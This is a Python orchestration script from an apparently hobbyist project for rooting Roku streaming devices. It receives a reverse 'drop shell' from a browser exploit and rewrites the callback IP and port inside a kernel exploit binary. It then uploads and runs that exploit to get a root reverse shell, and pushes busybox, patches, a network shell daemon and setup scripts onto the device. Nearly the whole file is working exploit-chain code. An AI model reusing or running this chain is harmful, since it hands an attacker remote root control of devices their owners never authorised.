#!/usr/bin/env python3
"""Root the device and run a batch of commands as root, printing the output.

  tools/root_patch.py [local-script.sh] [local:remote ...]

Listens for the drop shell (from exploit/root.js) and the root shell, then
optionally runs a script on the device and uploads extra files. It keeps
listening for the next run until killed (Ctrl-C to stop).

Config (config.json at the repo root, see console UI):
  listeners.drop.port          drop shell port (default 4466)
  listeners.root.port          root shell port (default 5566)
  listeners.externalTerm.*     start netshd on this port after root (default off)
  verboseLogs                  print extra progress
"""
import json
import os
import re
import shlex
import socket
import struct
import sys
import time
import urllib.request

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, HERE)
import jsonc  # noqa: E402

import devnet  # noqa: E402

PAYLOADS = os.path.join(ROOT, "payloads")
CONFIG = os.environ.get("POC_CONFIG") or os.path.join(os.path.dirname(ROOT), "config.jsonc")

SHELL = os.path.join(PAYLOADS, "rshell7.elf")
EXPLOIT = os.environ.get("EXPLOIT", os.path.join(PAYLOADS, "mali_tbl_5566.elf"))
BUSYBOX = os.path.join(PAYLOADS, "busybox")
PATCH6 = os.path.join(PAYLOADS, "patch6.elf")
NETSHD = os.path.join(PAYLOADS, "netshd.elf")
UNLOCK = os.path.join(PAYLOADS, "unlock.elf")
TERMSH = os.path.join(PAYLOADS, "term.sh")
DEVCFG = os.path.join(PAYLOADS, "device_config.sh")
WATCH = os.path.join(HERE, "console-watch.sh")


def load_config():
    try:
        return jsonc.load(CONFIG)
    except Exception:
        return {}


CFG = load_config()
LISTENERS = CFG.get("listeners") or {}
DROP_PORT = int((LISTENERS.get("drop") or {}).get("port", 4466))
ROOT_PORT = int((LISTENERS.get("root") or {}).get("port", 5566))
EXT_TERM = LISTENERS.get("externalTerm") or {}
EXT_TERM_ON = bool(EXT_TERM.get("enabled", False))
EXT_TERM_PORT = int(EXT_TERM.get("port", 2324))
VERBOSE = bool(CFG.get("verboseLogs", False))
DEVICE = CFG.get("device") or {}
ECP_MODE = str(DEVICE.get("ecpMode") or "")
DEVMODE = str(DEVICE.get("developerMode") or "")
GO_HOME = bool(DEVICE.get("goHome", True))
SHOW_CONSOLE = bool(DEVICE.get("showConsole", False))
CONSOLE_WATCH = bool(DEVICE.get("consoleWatch", True))
LAUNCH_APP = str(DEVICE.get("launchApp") or "")
BOOT_APP = str(DEVICE.get("bootApp") or "")  # device boot auto-launch ("" = none)
HISTORY = os.environ.get("POC_HISTORY", "")
DEVICE_IP = os.environ.get("DEVICE_IP", "")
PCIP = ""  # resolved in main(): config override -> route to device -> default route

# ARM movw/movt immediate encoding (same shape console.js uses):
#   inst = base | ((imm16 >>> 12) << 16) | (imm16 & 0xfff)
MOVW_BASE = 0xE3000000
MOVT_BASE = 0xE3400000
# mali_tbl_5566.elf: the root-shell callback sockaddr is built from a
# movw imm16 (low IP half) at 0x1308 and movt imm16 (high IP half) at 0x130c.
MTBL_MOVW_OFF = 0x1308
MTBL_MOVT_OFF = 0x130c


def pc_ip():
    pc, _dev = devnet.resolve_pc(CFG, DEVICE_IP)
    return pc


def arm_mov(imm16, is_movt):
    base = MOVT_BASE if is_movt else MOVW_BASE
    return (base | ((imm16 >> 12) << 16) | (imm16 & 0xfff)) & 0xFFFFFFFF


def ip_imm16s(ip):
    parts = [int(x) for x in ip.split(".")]
    lo = parts[0] | (parts[1] << 8)
    hi = parts[2] | (parts[3] << 8)
    return lo, hi


def patch_mtbl(src, ip, port=5566):
    """Patch the exploit ELF's baked callback sockaddr (IP + port) in memory."""
    import struct
    parts = [int(x) for x in ip.split(".")]
    ipw = parts[0] | (parts[1] << 8) | (parts[2] << 16) | (parts[3] << 24)
    saw = 0x0002 | ((port & 0xFF) << 24) | (((port >> 8) & 0xFF) << 16)
    blob = bytearray(src)
    # Current builds keep the sockaddr in a literal pool: (AF_INET, port)
    # followed by the IP word (baked 5566 / 10.0.0.1).  Match the baked
    # IP or the requested IP so patching twice is a no-op.
    i = -1
    for ipword in (0x0100000A, ipw):
        j = blob.find(struct.pack("<I", ipword))
        while j >= 4:
            if (struct.unpack_from("<I", blob, j - 4)[0] & 0xFFFF) == 0x0002:
                i = j - 4
                break
            j = blob.find(struct.pack("<I", ipword), j + 1)
        if i >= 0:
            break
    if i >= 0:
        curw = struct.unpack_from("<I", blob, i)[0]
        cur = struct.unpack_from("<I", blob, i + 4)[0]
        if (curw, cur) == (saw, ipw):
            return bytes(blob), False
        struct.pack_into("<I", blob, i, saw)
        struct.pack_into("<I", blob, i + 4, ipw)
        return bytes(blob), True
    # Older builds materialized the IP with movw/movt at fixed offsets.
    lo, hi = ip_imm16s(ip)
    want_movw = arm_mov(lo, False)
    want_movt = arm_mov(hi, True)
    cur = struct.unpack_from("<I", blob, MTBL_MOVW_OFF)[0]
    cur2 = struct.unpack_from("<I", blob, MTBL_MOVT_OFF)[0]
    if (cur, cur2) == (want_movw, want_movt):
        return bytes(blob), False
    for off, curw, want, kind in (
            (MTBL_MOVW_OFF, cur, want_movw, "movw"),
            (MTBL_MOVT_OFF, cur2, want_movt, "movt")):
        shape = curw & 0x0FF00000
        if shape not in (0x03000000, 0x03400000):
            raise ValueError("mtbl %s at 0x%x does not look like a movw/movt "
                             "(%08x) and no sockaddr literal was found"
                             % (kind, off, curw))
    struct.pack_into("<I", blob, MTBL_MOVW_OFF, want_movw)
    struct.pack_into("<I", blob, MTBL_MOVT_OFF, want_movt)
    return bytes(blob), True


def patch_script(src, ip):
    """Rewrite a shell script's POC_PC default (and any baked PC IP) to ip."""
    text = src.decode("latin1")
    text = re.sub(r"POC_PC=\$\{POC_PC:-[0-9.]+\}",
                  "POC_PC=${POC_PC:-%s}" % ip, text)
    return text.encode("latin1")


def out(b):
    text = b.decode("latin1", "replace")
    sys.stdout.write(text)
    sys.stdout.flush()
    if HISTORY:
        try:
            with open(HISTORY, "a") as f:
                for line in text.splitlines():
                    if line.strip():
                        f.write("root\t%s\n" % line[:1000])
        except OSError:
            pass


def note(msg):
    if VERBOSE:
        out(("[.] %s\n" % msg).encode())


def read_until(sock, marker, timeout=15.0, stream=False):
    """Read until marker.  stream=True emits complete lines through out() as
    they arrive: the device setup chain can run for minutes and the PC wait
    loop tails this log for progress before the marker arrives."""
    sock.settimeout(timeout)
    data = b""
    pending = b""
    try:
        while marker not in data:
            c = sock.recv(4096)
            if not c:
                break
            data += c
            if stream:
                pending += c
                while b"\n" in pending:
                    line, pending = pending.split(b"\n", 1)
                    out(line + b"\n")
    except socket.timeout:
        pass
    finally:
        sock.settimeout(None)
    if stream:
        if pending:
            out(pending)
    else:
        out(data)
    return data


def read_dur(sock, dur):
    end = time.time() + dur
    buf = b""
    sock.settimeout(0.2)
    while time.time() < end:
        try:
            c = sock.recv(4096)
        except socket.timeout:
            continue
        except OSError:
            break
        if not c:
            break
        buf += c
    sock.settimeout(None)
    out(buf)
    return buf


def upload(sock, local, remote, timeout=30.0):
    blob = local if isinstance(local, bytes) else open(local, "rb").read()
    note("upload %s -> %s (%d bytes)" % (local, remote, len(blob)))
    sock.sendall(("upload %s %d\n" % (remote, len(blob))).encode())
    read_until(sock, b"READY\n", 15.0)
    sock.sendall(blob)
    time.sleep(0.3)
    read_until(sock, b"roku> ", timeout)


def local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("1.1.1.1", 53))
        return s.getsockname()[0]
    except OSError:
        return ""
    finally:
        s.close()


def ecp(path, method="POST"):
    """Call the device's ECP API; returns the body or None."""
    if not DEVICE_IP:
        return None
    url = "http://%s:8060%s" % (DEVICE_IP, path)
    req = urllib.request.Request(url, data=b"" if method == "POST" else None,
                                 method=method)
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            return r.read()
    except Exception:
        return None


def listen(port):
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", port))
    s.listen(1)
    return s


def session(conn, s5, shell, expl, script, extras):
    conn.sendall(struct.pack(">I", len(shell)) + shell)
    read_until(conn, b"roku> ", 20.0)

    upload(conn, expl, "/tmp/own/mtbl", 15.0)
    rconn = None
    for attempt in range(1, 4):
        out(("[*] running exploit (attempt %d) ...\n" % attempt).encode())
        conn.sendall(b"/tmp/own/mtbl &\n")
        s5.settimeout(60.0)
        try:
            rconn, raddr = s5.accept()
        except socket.timeout:
            out(b"[!] no root shell yet\n")
            conn.sendall(b"echo DROP-ALIVE\n")
            if b"DROP-ALIVE" not in read_until(conn, b"DROP-ALIVE", 8.0):
                out(b"[!] drop shell is gone\n")
                break
            continue
        out(("[*] ROOT shell from %s:%d\n" % raddr).encode())
        break
    if rconn is None:
        out(b"[!] exploit did not get root\n")
        return
    read_until(rconn, b"roku> ", 15.0)

    # Publish the PC IP for device-side scripts (patchonly.sh reads it).
    if PCIP:
        rconn.sendall(("mkdir -p /nvram/tmp; echo %s > /nvram/tmp/pc_ip\n"
                       % PCIP).encode())
        read_until(rconn, b"roku> ", 5.0)

    try:
        upload(rconn, BUSYBOX, "/tmp/own/busybox", 60.0)
        upload(rconn, PATCH6, "/tmp/own/patch6", 15.0)
        # Live-patch the gated BBC Sounds package against the device's current
        # stock / catalog record before the bundle is uploaded (live_patch.py).
        # Only for persistence.method="gated" (restore uploads the gated zip);
        # the default bootHook deploy does not touch the gated wrapper. Any
        # failure keeps the existing bundle so the chain still runs.
        bundle = next((local for local, remote in extras
                       if remote == "/tmp/own/store.zip"), None)
        gated = next((local for local, remote in extras
                      if remote == "/tmp/own/581836-gated.zip"), None)
        if bundle and gated:
            try:
                import live_patch
                live_patch.run(rconn, rconn.getpeername()[0], bundle,
                               lambda m: out(("[*] %s\n" % m).encode()))
            except Exception as e:
                out(("[!] live patch skipped: %r\n" % e).encode())
        for local, remote in extras:
            upload(rconn, local, remote, 60.0)

        script_out = b""
        if script:
            upload(rconn, patch_script(open(script, "rb").read(), PCIP),
                   "/tmp/own/recon.sh", 15.0)
            rconn.sendall(
                ("POC_BOOT_APP=%s /tmp/own/busybox sh /tmp/own/recon.sh 2>&1\n"
                 % shlex.quote(BOOT_APP)).encode())
            # A factory-reset device chain (patch6 22s -> setup -> dev
            # installer flags + Application restart -> devweb -> channel
            # install) takes ~2-4 min; do not cut it off at 180s and do
            # stream the output so the PC wait loop sees progress.
            script_out = read_until(rconn, b"=== RECON-DONE", 600.0, stream=True)
            read_dur(rconn, 0.5)
        else:
            rconn.sendall(b"id; uname -a\n")
            read_dur(rconn, 1.5)

        # The store install closes the chain app (ECP Home), which removes the
        # root shell's plugin sandbox (/tmp/own, /proc/1/root).  setup.sh keeps
        # running detached in the real root, so skip the remaining in-sandbox
        # steps.  If the shell died before its marker, log one so restore.sh
        # does not wait out its 180 s timeout.
        if b"=== SANDBOX-GONE" in script_out or (
                script and b"=== RECON-DONE" not in script_out):
            if b"=== RECON-DONE" not in script_out:
                out(b"\n=== RECON-DONE (root shell closed; setup continues detached)\n")
            out(b"[*] app closed; store setup continues detached in the real root\n")
            return

        if EXT_TERM_ON:
            out(("[*] starting external terminal on :%d\n" % EXT_TERM_PORT).encode())
            # fresh name/inode: overwriting an already-executed binary gives
            # ETXTBSY ("upload: cannot open")
            rconn.sendall(b"/tmp/own/busybox rm -f /tmp/own/netshd2\n")
            read_until(rconn, b"roku> ", 5.0)
            upload(rconn, UNLOCK, "/tmp/own/unlock", 15.0)
            rconn.sendall(b"chmod 755 /tmp/own/unlock; /tmp/own/unlock 2>&1; echo UNLOCK-DONE\n")
            read_until(rconn, b"UNLOCK-DONE", 90.0)
            read_dur(rconn, 0.5)
            upload(rconn, NETSHD, "/tmp/own/netshd2", 15.0)
            upload(rconn, TERMSH, "/tmp/own/term.sh", 15.0)
            rconn.sendall(("/tmp/own/busybox sh /tmp/own/term.sh %d 2>&1\n"
                           % EXT_TERM_PORT).encode())
            read_until(rconn, b"=== RECON-DONE", 40.0)
            read_dur(rconn, 0.5)
        else:
            out(b"[*] external terminal disabled by config\n")

        if ECP_MODE or DEVMODE:
            out(("[*] device settings: ecp=%s developer=%s\n" %
                 (ECP_MODE or "-", DEVMODE or "-")).encode())
            upload(rconn, DEVCFG, "/tmp/own/device_config.sh", 15.0)
            rconn.sendall(("/tmp/own/busybox sh /tmp/own/device_config.sh '%s' '%s'\n" %
                           (ECP_MODE, DEVMODE)).encode())
            read_until(rconn, b"=== DEVCFG-DONE", 30.0)
            read_dur(rconn, 0.5)

        if CONSOLE_WATCH and LAUNCH_APP:
            # Device-side watchdog: relaunch the console over ECP loopback and
            # keep it foreground for the rest of the boot.
            pc_ip_now = PCIP or local_ip()
            upload(rconn, WATCH, "/tmp/own/console-watch.sh", 15.0)
            rconn.sendall(
                ("/tmp/own/busybox chmod 755 /tmp/own/console-watch.sh; "
                 "/tmp/own/busybox setsid /tmp/own/busybox sh /tmp/own/console-watch.sh "
                 "'%s' '%s' >/dev/null 2>&1 &\n" % (pc_ip_now, LAUNCH_APP)).encode())
            read_dur(rconn, 1.0)
        elif SHOW_CONSOLE and LAUNCH_APP and DEVICE_IP:
            # Relaunch the wrapper so the console page shows the log again
            # (the webview that ran the exploit is gone). Home is flaky, so
            # retry until ECP reports the home screen.
            out(b"[*] relaunching the console on the device\n")
            for _ in range(10):
                ecp("/keypress/Home")
                time.sleep(2)
                active = ecp("/query/active-app", "GET") or b""
                if b'type="home"' in active:
                    break
            if ecp("/launch/" + LAUNCH_APP) is None:
                out(b"[!] could not relaunch the app over ECP\n")
        elif GO_HOME:
            out(b"[*] returning to the home screen\n")
            rconn.sendall(
                b"/tmp/own/busybox wget -q -O /dev/null --post-data='' "
                b"http://127.0.0.1:8060/keypress/Home; echo HOME-DONE\n")
            read_until(rconn, b"HOME-DONE", 10.0)
            read_dur(rconn, 0.3)
    finally:
        try:
            if rconn is not None:
                rconn.close()
        except OSError:
            pass


def main():
    args = sys.argv[1:]
    script = None
    extras = []
    for a in args:
        if ":" in a:
            local, _, remote = a.partition(":")
            if not (os.path.exists(local) and remote):
                print("bad upload spec: %s" % a, file=sys.stderr)
                return 2
            extras.append((local, remote))
        else:
            script = a

    if script and not os.path.exists(script):
        print("script not found: %s" % script, file=sys.stderr)
        return 2

    shell = open(SHELL, "rb").read()
    expl_bytes = open(EXPLOIT, "rb").read()

    global PCIP
    PCIP = pc_ip()
    if PCIP:
        try:
            expl_bytes, changed = patch_mtbl(expl_bytes, PCIP, ROOT_PORT)
            if changed:
                out(("[*] patched %s callback -> %s:%d\n"
                     % (os.path.basename(EXPLOIT), PCIP, ROOT_PORT)).encode())
            else:
                out(("[*] %s callback already %s:%d\n"
                     % (os.path.basename(EXPLOIT), PCIP, ROOT_PORT)).encode())
        except Exception as e:
            out(("[!] could not patch %s: %s (uploading as-is)\n"
                 % (os.path.basename(EXPLOIT), e)).encode())
    else:
        out(b"[!] PC IP unknown - mtbl callback will use its baked IP\n")
    expl = expl_bytes

    s4 = listen(DROP_PORT)
    s5 = listen(ROOT_PORT)

    while True:
        out(("[*] waiting for device drop shell on :%d ...\n" % DROP_PORT).encode())
        try:
            conn, addr = s4.accept()
        except KeyboardInterrupt:
            return 0
        out(("[*] device shell from %s:%d\n" % addr).encode())
        try:
            session(conn, s5, shell, expl, script, extras)
        except KeyboardInterrupt:
            return 0
        except Exception as e:
            out(("[!] session failed: %r\n" % e).encode())
        finally:
            try:
                conn.close()
            except OSError:
                pass


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        sys.exit(0)
